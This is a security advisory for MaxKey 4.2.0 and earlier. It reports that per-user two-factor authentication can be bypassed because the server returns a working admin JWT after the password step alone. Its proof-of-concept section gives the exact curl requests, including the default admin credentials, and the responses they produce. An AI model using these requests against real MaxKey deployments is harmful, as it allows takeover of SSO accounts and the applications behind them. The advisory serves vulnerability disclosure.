---
title: Per-user two-factor authentication is not enforced on login
summary: Anyone with a MaxKey user's password can skip their two-factor code, because the server hands back a working login token before it asks for one.
ghsa: GHSA-g4rp-w5gg-cwjw
repo: dromara/MaxKey
severity: high
cwes: [CWE-287, CWE-308]
ecosystem: self-hosted
packages:
  - { name: dromara/MaxKey, affected: '<= 4.2.0' }
fixes:
  - https://github.com/dromara/MaxKey/commit/adff4ba145058b074f3497151681aa43866beb95
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: shimingxy, role: coordinator }
  - { login: shimingxy, role: remediation_developer }
timeline:
  - { date: 2026-10-21, event: reported }
  - { date: 2026-10-26, event: patched }
  - { date: 2026-10-26, event: published }
---

## Summary

A MaxKey account that has turned on per-user two-factor auth (TOTP, email or SMS) is only protected by it in the UI. When that user signs in with username and password, the server creates a full session and hands back a valid JWT before the one-time-code step, and nothing on later requests checks that the second factor was ever completed. So anyone who has the password can skip the code and use the token against the authenticated API, and for a 2FA-enabled account the second factor adds nothing.

## Proof of concept

Reproduced against MaxKey 4.2.0 started from its own docker-compose. The `admin` account has per-user 2FA switched on (`mxk_userinfo.AUTHNTYPE = 1`, TOTP), like any user who enabled it would.

```
S=http://<host>/sign

# 1. get the login state token
state=$(curl -s $S/login/get | jq -r .data.state)

# 2. sign in with username and password only, no one-time code
curl -s -X POST $S/login/signin -H 'Content-Type: application/json' \
  -d "{\"authType\":\"normal\",\"username\":\"admin\",\"password\":\"maxkey\",\"state\":\"$state\"}"
# -> {"code":0,"data":{"twoFactor":1,"username":"admin","token":"eyJ...","authorities":[...,"ROLE_ADMINISTRATORS"]}}
# twoFactor:1 says the server still considers the code step outstanding, yet it already returns a working token.

# 3. call a protected endpoint with that token, code step never done
curl -s $S/appList -H "Authorization: Bearer eyJ..."
# -> HTTP 200  {"code":0,"data":[ ... 14 authorised applications ... ]}

# same endpoint with no token, for contrast
curl -s $S/appList
# -> HTTP 401  {"status":401,"error":"Unauthorized"}
```

The token decodes to `{"sub":"admin","userId":"1", ...}` and carries `ROLE_ADMINISTRATORS`, so one password-only request yields a fully authenticated admin session even though the account requires a second factor. The password step authenticates and creates the session in `createOnlineTicket` regardless of 2FA, and `PermissionInterceptor`, the per-request gate, only checks the principal is non-null.

## Impact

For any account that relies on per-user 2FA, having the password is enough to take it over, and the second factor is never checked. MaxKey is an SSO server, so that account's reach extends to every application behind it. The attacker does need the account's valid password, which is the exact case 2FA is there for: phishing, reuse, or a leaked credential.
